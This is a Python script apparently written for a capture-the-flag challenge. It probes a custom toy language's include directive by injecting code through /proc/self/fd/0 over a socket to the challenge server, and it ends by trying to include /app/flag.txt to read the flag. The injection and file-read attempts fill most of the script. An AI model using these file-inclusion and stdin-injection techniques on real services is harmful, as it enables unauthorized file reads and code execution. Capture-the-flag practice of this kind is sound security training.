#!/usr/bin/env python3
"""
Approach 02 — FD0 injection
Test forage "/proc/self/fd/0" merging via stdin.
"""
import base64, socket, time, subprocess, os, sys

REMOTE = ("tcp.sasc.tf", 31337)

def send_b64_only(code):
    b64 = base64.b64encode(code.encode()).decode()
    s = socket.create_connection(REMOTE, timeout=5)
    s.settimeout(3)
    s.sendall((b64 + "\n").encode())
    time.sleep(0.9)
    data = b""
    s.settimeout(1)
    try:
        while True:
            c = s.recv(4096)
            if not c:
                break
            data += c
    except:
        pass
    s.close()
    return data.decode(errors="ignore")

def send_b64_plus_injected_after_delay(code, injected, delay_before_injected=0.6, shutdown_wr=False, extra_delay=0.8):
    """
    Send b64 line, wait, then send injected, optionally shutdown WR, then read.
    """
    b64 = base64.b64encode(code.encode()).decode()
    s = socket.create_connection(REMOTE, timeout=5)
    s.settimeout(3)
    s.sendall((b64 + "\n").encode())
    time.sleep(delay_before_injected)
    if injected:
        s.sendall(injected.encode())
    if shutdown_wr:
        try:
            s.shutdown(socket.SHUT_WR)
        except:
            pass
    time.sleep(extra_delay)
    data = b""
    s.settimeout(1)
    try:
        while True:
            c = s.recv(4096)
            if not c:
                break
            data += c
            if len(data) > 16384:
                break
    except socket.timeout:
        pass
    except Exception as e:
        data += f"\nERR {e}".encode()
    s.close()
    return data.decode(errors="ignore")

def send_b64_and_injected_together(code, injected):
    b64 = base64.b64encode(code.encode()).decode()
    payload = (b64 + "\n").encode() + injected.encode()
    s = socket.create_connection(REMOTE, timeout=5)
    s.settimeout(3)
    s.sendall(payload)
    # try shutdown
    try:
        s.shutdown(socket.SHUT_WR)
    except:
        pass
    time.sleep(0.9)
    data = b""
    s.settimeout(1)
    try:
        while True:
            c = s.recv(4096)
            if not c:
                break
            data += c
    except:
        pass
    s.close()
    return data.decode(errors="ignore")

def local_test(code, injected):
    open("/tmp/a.bbn","w").write(code)
    p = subprocess.Popen(["/home/kaizo/kapersky/pwn/babuin/babuin","/tmp/a.bbn"], stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    out, err = p.communicate(input=injected.encode(), timeout=2)
    return out.decode(), err.decode(), p.returncode

print("=== LOCAL FD0 tests ===")
tests = [
    ('forage "/proc/self/fd/0"\nbabuin main()\n\toutput("hi")\n\thoard 0\n', 'jungle Test\n\tfield1\n\n'),
    ('forage "/proc/self/fd/0"\nbabuin main()\n\toutput("hi")\n\thoard 0\n', ''),
    ('forage "/proc/self/fd/0"\nbabuin main()\n\toutput("hi")\n\thoard 0\n', 'babuin injected()\n\toutput("pwn")\n\thoard 42\n'),
    ('forage "/proc/self/fd/0"\nbabuin main()\n\tbanana x = injected()\n\toutput(string(x))\n\thoard 0\n', 'babuin injected()\n\toutput("from_injected")\n\thoard 42\n'),
]
for code, inj in tests:
    out, err, rc = local_test(code, inj)
    print(f"inj={inj[:30]!r} => out={out[:100]!r} err={err[:200]!r} rc={rc}")

print("\n=== REMOTE FD0 tests ===")
base_code = 'forage "/proc/self/fd/0"\nbabuin main()\n\toutput("hi")\n\thoard 0\n'
injected = 'jungle Test\n\tfield1\n\n'
# Test 1: b64 only, then injected after delay, no shutdown
print("Test1 delayed no shutdown")
print(send_b64_plus_injected_after_delay(base_code, injected, delay_before_injected=0.6, shutdown_wr=False)[:500])
time.sleep(0.5)
print("Test2 delayed with shutdown")
print(send_b64_plus_injected_after_delay(base_code, injected, delay_before_injected=0.6, shutdown_wr=True)[:500])
time.sleep(0.5)
print("Test3 together with shutdown")
print(send_b64_and_injected_together(base_code, injected)[:500])
time.sleep(0.5)
print("Test4 empty injected")
print(send_b64_plus_injected_after_delay(base_code, '', delay_before_injected=0.6, shutdown_wr=True)[:500])
time.sleep(0.5)
# Test with injected that defines function and main calls it
base_code2 = 'forage "/proc/self/fd/0"\nbabuin main()\n\tbanana x = injected()\n\toutput(string(x))\n\thoard 0\n'
injected2 = 'babuin injected()\n\toutput("from_injected")\n\thoard 42\n'
print("Test5 injected function")
print(send_b64_plus_injected_after_delay(base_code2, injected2, shutdown_wr=True)[:500])
time.sleep(0.5)
print("Test6 together")
print(send_b64_and_injected_together(base_code2, injected2)[:500])

# Try alternative fd
print("\n=== REMOTE alternative FD ===")
for fdpath in ["/proc/self/fd/0", "/dev/fd/0", "/proc/self/fd/1"]:
    code = f'forage "{fdpath}"\nbabuin main()\n\toutput("hi")\n\thoard 0\n'
    print(f"{fdpath} => {send_b64_only(code)[:300]!r}")

# Try nested forage via injected
print("\n=== REMOTE nested forage via injected ===")
nested_injected = 'forage "/app/flag.txt"\nbabuin main2()\n\toutput("nested")\n\thoard 0\n'  # but this will be merged and flag parse error?
# Actually injected content itself forages flag, but flag still invalid
base_nested = 'forage "/proc/self/fd/0"\nbabuin main()\n\toutput("hi")\n\thoard 0\n'
print(send_b64_and_injected_together(base_nested, 'forage "/app/flag.txt"\n')[:500])

